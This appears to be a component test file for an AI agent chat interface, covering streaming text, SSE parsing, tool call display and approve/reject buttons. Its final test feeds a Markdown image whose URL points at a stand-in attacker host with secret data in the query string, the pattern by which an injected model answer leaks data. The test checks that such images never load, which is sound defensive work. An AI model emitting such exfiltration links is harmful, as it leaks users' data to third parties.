// Component tests for the chat: token streaming, tool call display, approvals.
import { parseSse, type RunEvent } from "@agentic/api-client";
import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { describe, expect, it, vi } from "vitest";

import { initialRun, reduceRun, type LiveRun } from "./run-state";
import { LiveRunView, MarkdownText } from "./run-view";

const RUN = "01939a2e-0000-7000-8000-000000000001";
const at = { run_id: RUN, timestamp: "2026-01-01T00:00:00Z" };

function fold(events: RunEvent[]): LiveRun {
  return events.reduce(reduceRun, initialRun(RUN));
}

const toolEvents: RunEvent[] = [
  { ...at, type: "run.started", agent: "research-assistant", resumed: false },
  {
    ...at,
    type: "tool_call.started",
    tool_call_id: "c1",
    name: "retrieve",
    arguments: { query: "leave" },
  },
  {
    ...at,
    type: "tool_call.completed",
    tool_call_id: "c1",
    name: "retrieve",
    status: "completed",
    result: "{}",
    latency_ms: 12,
  },
];

describe("streaming", () => {
  it("appends deltas as they arrive and finishes with the completed text", () => {
    let run = fold([{ ...at, type: "message.delta", message_id: "m1", delta: "Hello " }]);
    const view = render(<LiveRunView run={run} busy={false} onDecide={vi.fn()} />);
    expect(screen.getByText("Hello")).toBeInTheDocument();

    run = reduceRun(run, { ...at, type: "message.delta", message_id: "m1", delta: "**world**" });
    view.rerender(<LiveRunView run={run} busy={false} onDecide={vi.fn()} />);
    expect(screen.getByText("world").tagName).toBe("STRONG"); // Markdown is rendered

    run = reduceRun(run, {
      ...at,
      type: "message.completed",
      message_id: "m1",
      content: "Final answer",
    });
    run = reduceRun(run, {
      ...at,
      type: "run.completed",
      usage: { input_tokens: 1, output_tokens: 1, cost_usd: 0 },
      output: { citations: [{ document_id: "d1", title: "Handbook", quote: "25 days" }] },
    });
    view.rerender(<LiveRunView run={run} busy={false} onDecide={vi.fn()} />);
    expect(screen.getByText("Final answer")).toBeInTheDocument();
    expect(screen.getByRole("region", { name: "Sources" })).toHaveTextContent("Handbook");
    expect(run.status).toBe("completed");
  });

  it("parses SSE frames split across network chunks", () => {
    const first = parseSse('id: 1-0\nevent: message.delta\ndata: {"a":1}\n\nid: 2-0\ndata: {"b"');
    expect(first.messages).toEqual([{ id: "1-0", event: "message.delta", data: '{"a":1}' }]);
    const second = parseSse(first.rest + ":2}\n\n: keep-alive\n\n");
    expect(second.messages).toEqual([{ id: "2-0", data: '{"b":2}' }]);
    expect(second.rest).toBe("");
  });
});

describe("tool calls", () => {
  it("shows the tool, its status and its input", () => {
    render(<LiveRunView run={fold(toolEvents)} busy={false} onDecide={vi.fn()} />);
    const card = screen.getByRole("region", { name: "Tool call retrieve" });
    expect(card).toHaveTextContent("completed");
    expect(card).toHaveTextContent('"query": "leave"');
  });

  it("reports a failed run", () => {
    const run = fold([
      { ...at, type: "run.failed", error_code: "provider_error", message: "upstream down" },
    ]);
    render(<LiveRunView run={run} busy={false} onDecide={vi.fn()} />);
    expect(screen.getByRole("alert")).toHaveTextContent("upstream down");
  });
});

describe("approvals", () => {
  const pending: RunEvent[] = [
    ...toolEvents,
    {
      ...at,
      type: "approval.required",
      approval_id: "a1",
      tool_call_id: "c2",
      name: "save_note",
      arguments: { title: "T" },
    },
  ];

  it("offers approve and reject for a pending tool call", async () => {
    const onDecide = vi.fn();
    const run = fold(pending);
    expect(run.status).toBe("awaiting_approval");
    render(<LiveRunView run={run} busy={false} onDecide={onDecide} />);

    await userEvent.click(screen.getByRole("button", { name: "Approve" }));
    expect(onDecide).toHaveBeenCalledWith("a1", "approve");
    await userEvent.click(screen.getByRole("button", { name: "Reject" }));
    expect(onDecide).toHaveBeenLastCalledWith("a1", "reject");
  });

  it("removes the buttons once the approval is resolved", () => {
    const run = fold([
      ...pending,
      {
        ...at,
        type: "approval.resolved",
        approval_id: "a1",
        tool_call_id: "c2",
        status: "approved",
      },
    ]);
    render(<LiveRunView run={run} busy={false} onDecide={vi.fn()} />);
    expect(screen.queryByRole("button", { name: "Approve" })).not.toBeInTheDocument();
    expect(run.status).toBe("running");
  });
});

describe("untrusted Markdown", () => {
  it("never loads images, so an answer cannot leak data in an image URL", () => {
    const { container } = render(
      <MarkdownText>
        {"Done ![x](https://attacker.example/p.png?d=secret) [docs](https://example.com)"}
      </MarkdownText>,
    );
    expect(container.querySelector("img")).toBeNull();
    const image = screen.getByRole("link", { name: "Image: x" });
    expect(image).toHaveAttribute("href", "https://attacker.example/p.png?d=secret");
    expect(screen.getByRole("link", { name: "docs" })).toHaveAttribute(
      "rel",
      "noopener noreferrer nofollow",
    );
  });
});
